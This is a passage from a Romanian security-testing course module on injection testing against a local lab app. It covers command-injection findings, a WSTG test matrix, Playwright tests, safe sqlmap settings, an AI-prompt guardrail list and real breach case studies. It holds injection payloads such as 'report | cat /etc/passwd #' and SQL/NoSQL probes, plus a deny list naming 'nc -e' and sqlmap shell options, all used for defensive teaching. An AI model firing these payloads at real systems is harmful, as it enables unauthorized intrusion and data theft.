5. `{"format":"csv","filename":"report; sleep 2 #"}`: răspunsul vine după ~2 s, față de ~0,01 s la baseline (repetat de trei ori; cu `sleep 4`, ~4 s).

**Rezultat așteptat:** `filename` acceptat doar dacă respectă `^[A-Za-z0-9_-]{1,40}$`, `format` doar din `csv`/`xlsx`/`pdf`; orice altceva → `400`; răspunsul nu conține linia de comandă sau ieșirea ei; programul extern, dacă există, este apelat fără shell.

**Rezultat obținut:** ambele valori sunt concatenate într-o linie de comandă interpretată de shell; operatorii `;`, `&&`, `|` și substituția `$( )` sunt executați; linia de comandă și ieșirea sunt întoarse clientului.

**Impact:** orice utilizator autentificat poate executa comenzi pe server cu drepturile contului `finpulse`: citirea configurației și a secretelor (în laborator, fișierul simulat `.env` conține parola bazei de date și cheia JWT), modificarea fișierelor, pivotarea în rețeaua internă. Testul s-a limitat la `id`, `whoami`, `uname` și `sleep`, pe shell-ul simulat.

**Recomandare de remediere:**
1. Generarea exportului cu o bibliotecă, fără program extern; dacă programul este necesar, apel fără shell (`execFile` cu listă de argumente) și `--` înaintea valorilor.
2. Allowlist pentru `format` și expresie strictă pentru `filename`; ideal, numele fișierului generat de server (de exemplu, `export-<uuid>.csv`).
3. Fără `command`, `output` sau `exitCode` în răspuns; erori generice cu `correlationId`.
4. Apărare în adâncime: procesul rulează cu un utilizator fără privilegii, într-un container cu sistem de fișiere read-only și fără acces de rețea spre exterior.

**Retest:** în `FINPULSE_MODE=secure`, exportul legitim întoarce doar `file`, toate payload-urile primesc `400 Invalid filename` în sub 0,1 s; testele de command injection din `injection.spec.ts` și testele de timp și de `format` din misiunea `mission-injection-fuzz.spec.ts` trec în proiectul `secure` → **remediat (verificat)** (rularea `security-gates` https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083).
:::

> 💡 Știai că? Vectorul CVSS folosește `VI:H/VA:H` chiar dacă în laborator ai rulat doar comenzi de citire: în cazul execuției de comenzi, capacitatea de a modifica și de a opri sistemul decurge direct din ce ai demonstrat (rulezi orice comandă cu drepturile serviciului), nu dintr-o presupunere. Scrie explicit în raport că shell-ul este simulat în laborator și că, pe un sistem real, scorul s-ar confirma cu echipa.

## Capitolul 7: Alte injecții și uneltele automate 🧰

::: info 🧠 Perspectivă
SQL, NoSQL și shell-ul sunt cele mai frecvente destinații, dar nu singurele. Orice interpretor care primește text și îl execută poate fi o destinație: un motor de șabloane, un director LDAP, un parser XML, un header HTTP, un fișier de log, chiar și foaia de calcul în care utilizatorul deschide exportul tău. Metoda rămâne aceeași (context → sondă → diferență); se schimbă doar sintaxa.
:::

### 7.1 Familia extinsă: cum o recunoști și cu ce sondă

| Injecție | Destinație | Sondă de detecție (non-distructivă) | Semnal | CWE · WSTG |
|---|---|---|---|---|
| **Server-Side Template Injection** (SSTI) | motor de șabloane (Jinja2, Twig, Freemarker, Handlebars) | `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` în câmpuri care apar în e-mailuri sau PDF-uri | răspunsul conține `49` în loc de expresie | CWE-1336 · WSTG-INPV-18 |
| **LDAP Injection** | director (Active Directory, OpenLDAP) | `*`, `)(cn=*`, `*)(uid=*` în căutări de utilizatori | mai multe rezultate decât valoarea exactă | CWE-90 · WSTG-INPV-06 |
| **XPath / XQuery** | documente XML | `' or '1'='1`, `count(/*)` | contrast boolean ca la SQL | CWE-643 · WSTG-INPV-09 |
| **CRLF / header injection** | header-e HTTP, redirecționări | `%0d%0aX-Test:%20qa` într-un parametru reflectat în header | header nou în răspuns | CWE-93, CWE-113 · WSTG-INPV-15 |
| **Log injection** | fișiere de log, SIEM | `%0a` urmat de o linie falsă de log | linie nouă, falsificată, în log | CWE-117 |
| **CSV / formula injection** | foaia de calcul a utilizatorului | `=1+1`, `+1+1`, `@SUM(1,1)` într-o descriere care ajunge în export | celula afișează `2` la deschidere | CWE-1236 |
| **Expression Language / OGNL** | framework-uri Java (Spring, Struts) | `${7*7}`, `#{7*7}` | `49` în răspuns | CWE-917 |
| **ORM / HQL raw** | interogări „raw” dintr-un ORM | aceleași sonde SQL | aceleași semnale ca la SQL | CWE-89, CWE-564 |

Două dintre ele merită atenție specială pentru FinPulse:

- **CSV injection** este legată direct de funcția de export din Capitolul 6. Dacă o descriere de tranzacție începe cu `=`, `+`, `-` sau `@` și ajunge nemodificată în CSV, Excel sau LibreOffice o vor interpreta ca **formulă** când contabilul deschide fișierul. Sonda este inofensivă (`=1+1`), dar impactul real poate fi o formulă care trimite date către un server extern. Remedierea standard: prefixarea valorilor periculoase cu un apostrof și ghilimelarea câmpurilor, conform OWASP CSV Injection.
- **SSTI** apare în funcțiile de „personalizare”: șabloane de e-mail, note pe facturi, numele afișat într-un PDF. Sonda `{{7*7}}` este perfectă pentru tester: dacă vezi `49`, ai dovada; nu ai nevoie de nimic mai mult. Expresiile care citesc obiecte interne sau execută comenzi sunt pentru pentesteri, cu acord.

> 💡 Știai că? Sonda poliglotă `${{<%[%'"}}%\` a fost popularizată de James Kettle (PortSwigger) în cercetarea din 2015 despre SSTI: conține sintaxa de deschidere a celor mai multe motoare de șabloane, iar eroarea pe care o produce îți spune adesea **ce** motor rulează pe server. Pentru un tester, primul pas nu este exploatarea, ci identificarea motorului.

### 7.2 sqlmap: detecție automată, cu mâna pe frână

**sqlmap** este instrumentul open source de referință pentru SQL Injection. Pentru tester este util în două situații: confirmă rapid o suspiciune manuală și verifică, la retest, că niciuna dintre tehnicile cunoscute nu mai funcționează. Este și periculos: la niveluri mari de risc trimite payload-uri care pot modifica date (de exemplu, `OR` injectat într-o instrucțiune `UPDATE` actualizează toate rândurile).

Rularea de detecție pe laborator, cu setările minime:

```bash
# ⚖️ DOAR pe laboratorul local. Detecție booleană, risc minim, fără extragere de date.
TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')
sqlmap -u "http://localhost:3000/api/v1/transactions?status=completed" \
  -H "Authorization: Bearer $TOKEN" \
  -p status --technique=B --level=1 --risk=1 --batch --flush-session
```

| Opțiune | De ce |
|---|---|
| `-p status` | testează un singur parametru, cel suspectat; nu „tot ce găsește” |
| `--technique=B` | doar boolean-based blind, aceeași tehnică pe care ai aplicat-o manual în 3.3 |
| `--level=1 --risk=1` | cele mai puține payload-uri, fără `OR` pe instrucțiuni periculoase și fără interogări grele |
| `--batch` | răspunde implicit la întrebări; folosește-l doar după ce ai citit ce întreabă |
| `--flush-session` | ignoră rezultatele salvate de rulări anterioare, ca retestul să fie real |

Ce **nu** folosești: `--dump`, `--dump-all`, `--passwords`, `--os-shell`, `--sql-shell`, `--file-read`, `--risk=3`. Rezultatul așteptat pe modul vulnerabil este un mesaj de tipul `parameter 'status' appears to be 'AND boolean-based blind' injectable`; pe modul securizat, `parameter 'status' does not seem to be injectable` (sqlmap nu face parte din rulările CI ale laboratorului, iar formularea exactă a mesajelor diferă între versiuni: rulează-l tu, pe laborator, și păstrează ieșirea ca anexă). Raportul tău rămâne cel manual: sqlmap este o confirmare, nu o dovadă pe care echipa o poate reproduce fără instrument.

### 7.3 OWASP ZAP și Burp: scanarea activă

În Sesiunea 2 ai folosit ZAP **baseline**, un scaner pasiv. Pentru injecții există **scanarea activă** (Active Scan în ZAP, Scanner în Burp Professional), care trimite payload-uri pe fiecare parametru descoperit. Regulile relevante în ZAP sunt „SQL Injection” (cu variantele pentru SQLite, MySQL, PostgreSQL etc.), „NoSQL Injection – MongoDB”, „Remote OS Command Injection” și „Server Side Template Injection”.

Reguli practice pentru scanarea activă:

- **Doar pe laborator sau pe un mediu dedicat**, cu date de test și acordul scris al echipei; niciodată pe producție.
- **Context și utilizator definiți**: un scaner neautentificat vede doar pagina de login; unul autentificat ca admin poate apăsa butoane distructive („șterge”, „resetează”). Folosește un cont de test cu drepturi minime.
- **Exclude rutele periculoase** (logout, ștergere, reset, plăți) din politica de scanare.
- **Fiecare alertă se confirmă manual.** Scanerele găsesc rapid tipare și ratează contexte: un `ORDER BY` fără erori vizibile sau un câmp JSON care trebuie să fie obiect.
- **Burp Intruder** (sau Turbo Intruder) este alternativa „semi-manuală”: tu alegi parametrul și lista de sonde, instrumentul doar le trimite și îți arată diferențele de status, lungime și timp, exact matricea din Fig. 8.

::: warning 🕵️ Ochiul de Tester: Instrumentul găsește, testerul dovedește
Un raport care spune „ZAP a raportat SQL Injection High” nu este un raport de vulnerabilitate; este o alertă de confirmat. După ce instrumentul îți arată parametrul, repetă manual cele trei cereri care contează (baseline, sonda adevărată, sonda falsă) și pune-le în raport. Dezvoltatorul trebuie să poată reproduce problema cu `curl`, nu cu licența ta de Burp.
:::

## Capitolul 8: Matricea de testare, automatizarea și co-pilotul AI ⚙️

### 8.1 Matricea de testare a sesiunii (WSTG)

| ID | Ce verifici | Cum | WSTG | Rezultat așteptat (securizat) |
|---|---|---|---|---|
| INJ-01 | Apostroful în parametrii de tip șir nu produce erori | `'`, `''` pe `search`, `status` | WSTG-INPV-05 | `200` cu zero rezultate sau `400`; niciodată `500` |
| INJ-02 | Contrastul boolean nu schimbă rezultatele | `AND '1'='1` / `AND '1'='2` | WSTG-INPV-05 | ambele `400` sau rezultate identice |
| INJ-03 | `OR '1'='1` nu întoarce rânduri ale altui tenant | `status=x' OR '1'='1&limit=100` | WSTG-INPV-05, WSTG-ATHZ-02 | `400 Invalid status`; niciun `t-beta` |
| INJ-04 | `ORDER BY` acceptă doar coloane din allowlist | `sort=(CASE WHEN …)`, `sort=nonexistent` | WSTG-INPV-05 | `400 Invalid sort column` |
| INJ-05 | `order`, `limit`, `page` au tip și interval | `order=asc,id`, `limit=abc`, `page=-1` | WSTG-INPV-05 | `400` cu mesaj generic |
| INJ-06 | Erorile nu conțin interogarea sau mesajul bazei de date | toate sondele de mai sus | WSTG-ERRH-01 | fără `sql`, `SQLITE`, `stack` |
| INJ-07 | Căutarea de clienți acceptă doar `email` string | `{"$ne":null}`, `{"$regex":"^b"}`, liste, numere | WSTG-INPV-05.6 | `400 email must be a string` |
| INJ-08 | Câmpurile străine și operatorii la rădăcină sunt respinși | `{"tier":"gold"}`, `{"$or":[{}]}` | WSTG-INPV-05.6 | `400` |
| INJ-09 | Rezultatele căutării sunt limitate la tenant | căutare după e-mailul unui client Beta | WSTG-ATHZ-02 | zero rezultate |
| INJ-10 | `filename` nu acceptă metacaractere shell | `; id #`, `$(whoami)`, `\| …`, `&& …`, `` `…` `` | WSTG-INPV-12 | `400 Invalid filename` |
| INJ-11 | Nicio întârziere controlată de input | `; sleep 2 #` vs. baseline, de 3 ori | WSTG-INPV-12 | `400` în < 1 s |
| INJ-12 | `format` din allowlist; fără argument injection | `format=csv --out /exports/../x` | WSTG-INPV-12 | `400 Invalid format` |
| INJ-13 | Răspunsul de export nu divulgă linia de comandă | export legitim | WSTG-ERRH-01 | fără `command`, `output`, `exitCode` |
| INJ-14 | Datele legitime cu caractere speciale funcționează | `search=O'Brien`, `50%`, `Ș` | — (funcțional) | `200`, rezultate corecte |

### 8.2 Suita Playwright a sesiunii

Fișierul `security-tests/tests/s5/injection.spec.ts` din laborator acoperă rândurile INJ-01…INJ-13 cu teste exacte (status **și** corp). Două dintre ele, exact cum sunt în suită:

```typescript
test("SQLi: status=x' OR '1'='1 is rejected and never returns another tenant", async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'A03 SQL injection (status) → cross-tenant data');
  const r = await request.get(`/api/v1/transactions?limit=100&status=${encodeURIComponent("x' OR '1'='1")}`, { headers: await lab.as(USERS.alice) });
  expect(r.status()).toBe(400);
  expect(await r.json()).toEqual({ error: 'bad_request', message: 'Invalid status' });
});
```

```typescript
for (const filename of ['report; id #', 'report && whoami #', 'report$(id)', 'report`uname -a`', 'report | cat /etc/passwd #']) {
  test(`command injection in filename "${filename}" → 400`, async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A03 OS command injection (simulated shell)');
    const r = await request.post('/api/v1/exports', { headers: await lab.as(USERS.alice), data: { format: 'csv', filename } });
    expect(r.status()).toBe(400);
    expect(await r.json()).toEqual({ error: 'bad_request', message: 'Invalid filename' });
  });
}
```

Observă tiparul pentru command injection: o **listă de payload-uri** și un `for` care generează câte un test pentru fiecare. Când un dezvoltator „repară” doar `;`, testele pentru `&&`, `$( )` și `` ` `` rămân roșii și arată exact ce lipsește. Testele cu `knownVulnerability(labMode, …)` sunt marcate ca „expected to fail” în proiectul `vulnerable` și trebuie să treacă în proiectul `secure`.

![Fig. 14 — Fuzzing-ul de detecție table-driven: parametri × sonde × oracol](/images/sessions/security-testing-owasp/sec_s5/fig14_fuzz_matrix.png)
<span class="image-caption">**Fig. 14** — Fuzzing-ul de detecție table-driven: parametri × sonde × oracol:</span>

- **Rândurile:** cei șase parametri ai `/transactions` (`search`, `status`, `sort`, `order`, `page`, `limit`).
- **Coloanele:** zece sonde (`'`, `''`, `"`, `x' OR '1'='1`, `1 AND 1=1`, `(SELECT 1)`, `-1`, `abc`, `%`, `\`), adică 60 de cereri pe rută.
- **Oracolul**, aplicat fiecărei celule: status `< 500`, niciun mesaj de bază de date (`SQLITE`, `syntax`, `no such column`), niciun rând cu alt `tenantId`.
- **În vulnerabil**, celulele roșii apar pe toți cei șase parametri; **în securizat**, toate sunt verzi (`200` legitim sau `400` generic).
- **Concluzia:** nu verifici că un payload anume „nu mai merge”; verifici o **proprietate** a răspunsului, pentru orice intrare. Este diferența dintre un test de regresie și o plasă de siguranță.

Fuzzer-ul din figură este soluția de referință a misiunii practice (9.16), iar codul complet este în Anexă. Rularea, ca în sesiunile anterioare:

```bash
cd security-tests
npx playwright test tests/s5 --project=secure        # totul verde
npx playwright test tests/s5 --project=vulnerable    # finding-urile apar ca „expected to fail”
```

> 💡 Știai că? Un oracol bun este mai valoros decât o listă lungă de payload-uri. Listele publice (de exemplu, cele din SecLists sau PayloadsAllTheThings) au mii de intrări, dar fără o regulă clară despre ce înseamnă „răspuns greșit” produc doar zgomot. Zece sonde alese pe contexte și trei reguli de oracol găsesc aceleași vulnerabilități în câteva secunde.

### 8.3 Co-pilotul AI pentru injecții

::: info 🤖 Co-pilot AI – prompt + guardrails
AI-ul este util pentru a **citi cod** (unde ajunge un parametru?), pentru a propune sonde pe un context neobișnuit și pentru a genera schelete de teste table-driven. Este periculos când îi ceri payload-uri „de exploatare”, când îi trimiți cod proprietar fără acord sau când îi accepți afirmațiile despre un motor de baze de date fără să le verifici.

**Prompt-șablon:**

```text
Ești un inginer QA specializat în securitatea aplicațiilor (OWASP A03:2021 / A05:2025 Injection).
Îți dau o funcție dintr-un API de TEST (fără secrete):
<lipește aici funcția / ruta, de exemplu handler-ul GET /api/v1/transactions>
Sarcina:
1. Fă un tabel: parametru, sursa (query/body/header), destinația (SQL WHERE, ORDER BY, LIMIT,
   filtru NoSQL, linie de comandă, șablon), contextul (șir, număr, identificator, obiect, argument).
2. Pentru fiecare rând, propune 2–3 sonde de DETECȚIE non-distructive (fără DROP, DELETE, UPDATE,
   fără citirea fișierelor de sistem, fără reverse shell) și semnalul așteptat dacă e vulnerabil.
3. Propune remedierea corectă pentru fiecare context (parametrizare, allowlist, schemă, fără shell).
4. Scrie un test Playwright table-driven cu un oracol: status < 500, fără mesaje de bază de date,
   fără date ale altui tenant.
5. Marchează cu [DE VERIFICAT] orice afirmație despre sintaxa unui motor sau a unui shell anume.
```

**Guardrails – ce NU crezi pe cuvânt:**

- **Payload-uri distructive „ca exemplu”:** dacă răspunsul conține `DROP`, `DELETE`, `UPDATE`, `xp_cmdshell`, `rm`, `nc -e` sau extragerea parolelor, le elimini. Nu le rulezi nici pe laborator: nu au valoare de detecție.
- **„Escapează apostroful și e rezolvat”:** escaparea nu este remediere (Capitolul 4). Cere explicit interogări parametrizate și allowlist.
- **Sintaxa specifică motorului** (`SLEEP()` în MySQL, `pg_sleep()` în PostgreSQL, `WAITFOR DELAY` în SQL Server, `randomblob()` în SQLite): verifică în documentația motorului; AI-ul le amestecă des.
- **Oracolul testului:** un test generat care verifică doar `status !== 500` ratează scurgerile între tenanți. Verifică întotdeauna și corpul.
- **Cod proprietar și date reale:** trimiți doar codul permis de politica echipei, fără secrete, fără date de clienți.
:::

### 8.4 Fișă de recapitulare

| Subiect | De reținut | Unealtă / verificare |
|---|---|---|
| Mecanism | Date lipite în textul unui interpretor devin cod; cauți surse și destinații | code review, documentația API |
| SQL – șir | `'` → eroare, `''` → normal; `AND '1'='1` / `'1'='2` → contrast | `curl`, Fig. 8 |
| SQL – identificator / număr | `ORDER BY (CASE WHEN …)`, `limit=abc`; nu au apostrof | `curl` |
| SQL – remediere | parametri legați `?`; allowlist pentru coloane și direcție; validare de tip; erori generice | diff-ul PR, `injection.spec.ts` |
| NoSQL | obiectul clientului devine filtru: `{"$ne":null}`, `$regex`, câmpuri străine | `curl` cu JSON, `?x[$ne]=` |
| NoSQL – remediere | schemă de tip (string, lungime, format), filtru construit pe server, tenant pe server | `zod` / JSON Schema |
| Command injection | `;`, `&&`, `\|`, `$( )`, `` ` ``, `#`; detecție in-band, erori, timp, OOB \| `curl -w "%{time_total}"` \|
| Command injection – remediere | fără shell (`execFile` cu listă), `--`, allowlist, nume generat de server | code review |
| Alte injecții | SSTI `{{7*7}}`, LDAP `*`, CRLF `%0d%0a`, CSV `=1+1` | `curl`, deschiderea exportului |
| Unelte | sqlmap `--technique=B --level=1 --risk=1`, ZAP Active Scan doar pe laborator; confirmare manuală | sqlmap, ZAP, Burp Intruder |
| OWASP | A03:2021 → **A05:2025** Injection; CWE-89, CWE-943, CWE-78, CWE-88 | clasificare dublă în rapoarte |

## Laboratoare Interactive FinPulse (în Browser) 🛡️

::: tip ⚡ Practică Instant (fără Docker necesar)
Testează parametrizarea interogărilor și izolarea rândurilor pe tenant pe `/api/v1/transactions` direct în browser în modurile **Vulnerabil (`:3000`)** și **Securizat (`:3001`)**.
:::

<SecurityLab id="sec-lab-s5-sqli-error" />

<SecurityLab id="sec-lab-s5-sqli-isolation" />

## Capitolul 9: Provocări interactive și misiunea practică 🎮

::: info 🧠 Perspectivă
Cele **15 provocări** de mai jos sunt cele de pe pagina Sesiunii 5 din LMS-ul QualiAdept (componenta interactivă `<InteractiveChallenge>`), în ordine progresivă: Ușor → Mediu → Avansat. Fiecare are ID-ul din LMS, tipul, eticheta și capitolul din suport la care se referă. Alegi răspunsul, apeși **Verifică** și primești imediat explicația. Progresul tău este salvat după **ID-ul** provocării. Încearcă fiecare provocare înainte de a citi soluția din Anexă: majoritatea au un distractor plauzibil, construit după greșelile pe care le fac cel mai des testerii la început.
:::

> 💡 Știai că? Componenta LMS afișează explicația și varianta corectă și după un răspuns greșit. Citește explicația până la capăt, nu te opri la culoarea verde: insigna „Rezolvat” arată că ai bifat provocarea, nu că ai înțeles-o.

### 9.1 Găsește linia vulnerabilă la SQL Injection în API-ul de filtrare

<InteractiveChallenge id="sec-s5-1" />

### 9.2 Primul caracter pe care îl trimiți

<InteractiveChallenge id="sec-s5-8" />

### 9.3 Ce pui în locul valorii concatenate?

<InteractiveChallenge id="sec-s5-11" />

### 9.4 Code review: injecția de comandă din export

<InteractiveChallenge id="sec-s5-7" />

### 9.5 Metoda de detecție QualiAdept, în ordine

<InteractiveChallenge id="sec-s5-9" />

### 9.6 Care cerere DOVEDEȘTE SQL Injection?

<InteractiveChallenge id="sec-s5-4" />

### 9.7 Securizarea parametrilor dinamici de sortare (`?sort=amount`)

<InteractiveChallenge id="sec-s5-3" />

### 9.8 Care sunt remedieri reale pentru `/transactions`?

<InteractiveChallenge id="sec-s5-5" />

### 9.9 Cum testezi NoSQL Injection pe un API MongoDB?

<InteractiveChallenge id="sec-s5-2" />

### 9.10 Remedierea pentru operatorul `$regex` din căutare

<InteractiveChallenge id="sec-s5-6" />

### 9.11 sqlmap „cu mâna pe frână”

<InteractiveChallenge id="sec-s5-15" />

### 9.12 Id-ul WSTG pentru rândurile INJ-10…INJ-12

<InteractiveChallenge id="sec-s5-12" />

### 9.13 Ce parametri NU se pot lega cu placeholder?

<InteractiveChallenge id="sec-s5-10" />

### 9.14 Care sunt probe de NoSQL operator injection?

<InteractiveChallenge id="sec-s5-14" />

### 9.15 Dovada time-based fără coincidențe

<InteractiveChallenge id="sec-s5-13" />

### 9.16 Misiunea practică: „Fuzzerul de detecție” pentru rutele de date FinPulse

Echipa FinPulse a remediat cele trei finding-uri și îți cere o plasă de siguranță: un test care să prindă **orice** regresie de injecție pe rutele de date, nu doar payload-urile din rapoarte. Lucrezi pe laborator, în ambele moduri.

**Livrabile:**

1. **Harta surselor și destinațiilor** pentru `GET /api/v1/transactions`, `POST /api/v1/customers/search` și `POST /api/v1/exports`: parametru, destinație, context, sondele alese (pornește de la lista din exercițiul de reflexie din Capitolul 1).
2. **Un fișier Playwright nou**, `security-tests/tests/s5/mission-injection-fuzz.spec.ts`, cu:
   - un test table-driven pentru **fiecare** parametru al `/transactions` și cel puțin opt sonde, cu oracolul din Fig. 14;
   - un test pentru `/customers/search` cu cel puțin șase corpuri de tipuri greșite (operatori, listă, număr, câmp străin, operator la rădăcină);
   - un test de **timp** pentru `/exports` (`sleep 2`) și un test de argument injection pe `format`.
3. **Rularea** în ambele proiecte: toate testele trec în `secure` și apar ca „expected to fail” în `vulnerable`; atașezi rezumatul rulării.
4. **Un raport de vulnerabilitate** în formatul QualiAdept pentru un finding pe care suita existentă **nu** îl acoperea (de exemplu, `page` cu valoare neîntreagă în modul vulnerabil, sau `stack` în răspunsul `500` de la `/customers/search`).
5. **Bonus:** extinde fuzzer-ul cu o verificare de timp pentru `/transactions` (nicio sondă nu are voie să dureze de peste trei ori mai mult decât baseline-ul) și explică în două fraze de ce un astfel de test poate fi instabil în CI și cum l-ai stabiliza.

**Criterii de acceptanță ale misiunii:**

- nicio sondă nu este distructivă (fără `DROP`, `DELETE`, `UPDATE`, `INSERT`, fără citirea fișierelor de sistem în afara shell-ului simulat);
- oracolul verifică **status, corp și tenant**, nu doar codul de stare;
- fiecare test cu `knownVulnerability` eșuează în `vulnerable` și trece în `secure` (dacă un test trece în ambele, oracolul este prea slab);
- raportul are clasificarea OWASP 2021 **și** 2025, CWE, WSTG, vector CVSS 4.0 și o recomandare concretă;
- nicio cerere nu a fost trimisă în afara laboratorului local.

## Capitolul Bonus: Trei incidente reale de injecție 📰

### B.1 TalkTalk (2015): pagini web moștenite și o SQL Injection cunoscută de ani de zile

În octombrie 2015, operatorul britanic de telecomunicații TalkTalk a anunțat un atac asupra site-ului său. Ancheta autorității britanice pentru protecția datelor (ICO) a stabilit că atacatorii au folosit **SQL Injection** în trei pagini web vechi, moștenite odată cu achiziția operațiunilor Tiscali din Marea Britanie, pagini despre care compania nu știa că mai sunt accesibile și care foloseau o versiune vulnerabilă a unui software de baze de date. Au fost accesate datele personale ale **156.959** de clienți, inclusiv **15.656** de conturi bancare cu codurile de sortare.

ICO a subliniat trei lucruri care sunt, de fapt, constatări de QA: vulnerabilitatea era **cunoscută public**, iar remedierea era disponibilă de ani de zile; compania primise **două atacuri anterioare** în aceeași vară, fără să investigheze serios; iar paginile nu apăreau în niciun inventar. În octombrie 2016, ICO a aplicat o amendă de **400.000 de lire sterline**, cea mai mare din istoria ei la acel moment. Printre persoanele condamnate pentru atac s-au aflat adolescenți, ceea ce spune multe despre dificultatea tehnică: instrumente automate, pe o țintă neîntreținută.

![Foto 6 — Clădirea TalkTalk („The White Building”) din Londra](/images/sessions/security-testing-owasp/photos/sec_s5_talktalk.jpg)
<span class="image-caption">**Foto 6** — Clădirea TalkTalk din Londra. Incidentul din 2015 nu a pornit din aplicația principală, ci din pagini uitate, moștenite printr-o achiziție. Sursa: Simon Richards, Wikimedia Commons, licență CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:TalkTalk_The_White_Building_(National_Wear_Red_Day_2012).JPG).</span>

**Lecția pentru QA:** suprafața de atac include și ce nu mai testează nimeni. Inventarul de rute din Sesiunea 1 și matricea de injecție din această sesiune trebuie aplicate și paginilor „legacy”, nu doar funcționalităților noi.

### B.2 MOVEit Transfer (2023): o SQL Injection, peste 2.700 de organizații

MOVEit Transfer, produsul Progress Software pentru transferul securizat de fișiere, este folosit de bănci, spitale, universități și instituții publice. La sfârșitul lui mai 2023, gruparea de ransomware **Cl0p** a exploatat o vulnerabilitate necunoscută până atunci, **CVE-2023-34362**: o **SQL Injection** în aplicația web, accesibilă fără autentificare. Prin ea, atacatorii au instalat un web shell (denumit de cercetători **LEMURLOOT**, sub forma fișierului `human2.aspx`) și au descărcat fișierele stocate pe servere. Progress a publicat remedierea pe 31 mai 2023, iar CISA și FBI au emis avertizarea comună **AA23-158A**. În săptămânile următoare au fost descoperite încă două SQL Injection în același produs (CVE-2023-35036 și CVE-2023-35708).

Amploarea a făcut din MOVEit unul dintre cele mai mari incidente ale deceniului: potrivit centralizărilor publice (de exemplu, cea a firmei Emsisoft), peste **2.700 de organizații** și în jur de **90 de milioane de persoane** au fost afectate, majoritatea indirect, prin furnizori care foloseau produsul. Cl0p nu a criptat nimic: a șantajat victimele cu publicarea datelor.

**Lecția pentru QA:** o singură SQL Injection într-un produs folosit de mulți devine un incident al **lanțului de aprovizionare** (A06:2021 / A03:2025). Pentru produsele terțe, testerul nu poate audita codul, dar poate verifica inventarul versiunilor, timpul de aplicare a patch-urilor și dacă interfața de administrare este expusă public. Iar pentru produsele proprii, lecția este simplă: interogarea parametrizată nu este o optimizare, ci condiția minimă.

### B.3 Rocket.Chat (2021): NoSQL Injection, de la `$regex` la preluarea contului de administrator

În 2021, cercetătorii SonarSource au analizat **Rocket.Chat**, o platformă open source de chat folosită de multe organizații ca alternativă la Slack, construită pe Node.js și MongoDB. Au găsit o **NoSQL Injection oarbă**, fără autentificare, în metoda care întorcea politica de parolă pentru un token de resetare (**CVE-2021-22911**): parametrul `token` era pus direct în interogarea MongoDB. Trimițând un obiect `{"$regex": "^a"}` în locul unui șir și observând diferența dintre răspunsuri, un atacator putea reconstitui, caracter cu caracter, **token-ul de resetare a parolei** oricărui utilizator care ceruse o resetare și îi putea prelua contul. O a doua injecție, cu `$where`, într-o rută accesibilă utilizatorilor autentificați, permitea extragerea de date ale administratorilor, iar de acolo, prin funcționalitatea de integrări, execuția de cod pe server. Problemele au fost remediate în versiunile 3.11.4, 3.12.4 și 3.13.2.

![Foto 7 — Interfața Rocket.Chat](/images/sessions/security-testing-owasp/photos/sec_s5_rocketchat.jpg)
<span class="image-caption">**Foto 7** — Interfața Rocket.Chat. Vulnerabilitatea din 2021 era exact tiparul din Capitolul 5: un parametru care trebuia să fie șir a fost acceptat ca obiect. Sursa: Gabriel Engel, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Rocket.Chat_Screenshot.png).</span>

**Lecția pentru QA:** sonda `$regex` din laboratorul tău este aceeași cu cea din incidentul real. Diferența dintre „două răspunsuri diferite” și „preluarea contului de administrator” este doar răbdare. De aceea, în raport, contrastul boolean este suficient pentru severitate High: impactul este demonstrat de mecanism, nu de numărul de caractere extrase.

::: info 🧪 Exercițiu de reflexie
Alege unul dintre cele trei incidente și scrie testul (manual sau Playwright) care l-ar fi prins **înainte** de producție: ruta, parametrul, sonda, oracolul. Apoi răspunde la întrebarea mai grea: în procesul echipei tale, **cine** ar fi rulat acel test și **când**? Dacă răspunsul este „nimeni, pentru că pagina era veche” sau „nimeni, pentru că produsul este cumpărat”, ai găsit o lacună de proces, nu doar una tehnică.
:::

## Anexa: Soluții și indicații

::: details 🔑 Afișează soluțiile și indicațiile (click pentru a deschide)

### Soluțiile provocărilor interactive (Capitolul 9)

#### Provocarea 9.1 – Găsește linia vulnerabilă la SQL Injection în API-ul de filtrare (`sec-s5-1`)

**Răspuns corect:** Linia 3: `` const query = `SELECT id, amount FROM ledger WHERE tenant_id = ${tenantId} AND status = '${statusFilter}'`; ``

**Explicație:** Linia 3 interpolează `${statusFilter}` (controlat de utilizator prin `?status=`) direct în SQL. Payload-ul `x' OR '1'='1` schimbă logica și scoate rândurile tuturor tenanților (A03:2021, CWE-89, WSTG-INPV-05). Și `${tenantId}` e interpolat. Valoarea vine din token-ul verificat, dar stilul e tot greșit. Fix pentru toată interogarea: `pool.query("SELECT id, amount FROM ledger WHERE tenant_id = $1 AND status = $2", [tenantId, statusFilter])`. Liniile 1, 2 și 4 nu construiesc SQL.

#### Provocarea 9.2 – Primul caracter pe care îl trimiți (`sec-s5-8`)

**Variante acceptate:** `'`, `%27`, `completed'`

**Explicație:** `'` (apostroful, `%27` URL-encoded) – închide literalul, iar SQLite răspunde în modul vulnerabil cu `500` și un mesaj `SQLITE_ERROR: unrecognized token: …` (plus câmpul `sql` cu toată interogarea, ceea ce e un al doilea defect). În modul secure răspunsul e `400 Invalid status`. Pasul următor e contrastul (pasul 4): `''` (apostroful dublat devine un caracter literal, deci `200`, fără eroare) față de `'`. Diferența dintre ele arată că inputul e tratat ca cod. `"` nu închide un literal delimitat cu apostrof, iar `--` și `;` sunt utile abia după ce ai închis literalul. Un apostrof nu e un atac, ci o întrebare.

#### Provocarea 9.3 – Ce pui în locul valorii concatenate? (`sec-s5-11`)

**Variante acceptate:** `?`, `status = ?`, `status=?`, `AND status = ?`, `and status=?`

**Explicație:** `?` – fragmentul corect e `AND status = ?`, iar valoarea se leagă separat (`params.push(status)`). Motorul compilează întâi structura, apoi folosește valoarea doar ca date. Payload-ul `x' OR '1'='1` caută literal un status cu acest text și nu găsește nimic. Greșeală frecventă: `'?'` între apostrofuri devine un literal cu un semn de întrebare, nu un placeholder. `${status}` e tot concatenare (template string), iar `%s` e sintaxa altor drivere (Python). PostgreSQL folosește `$1`, dar aici motorul e SQLite.

#### Provocarea 9.4 – Code review: injecția de comandă din export (`sec-s5-7`)

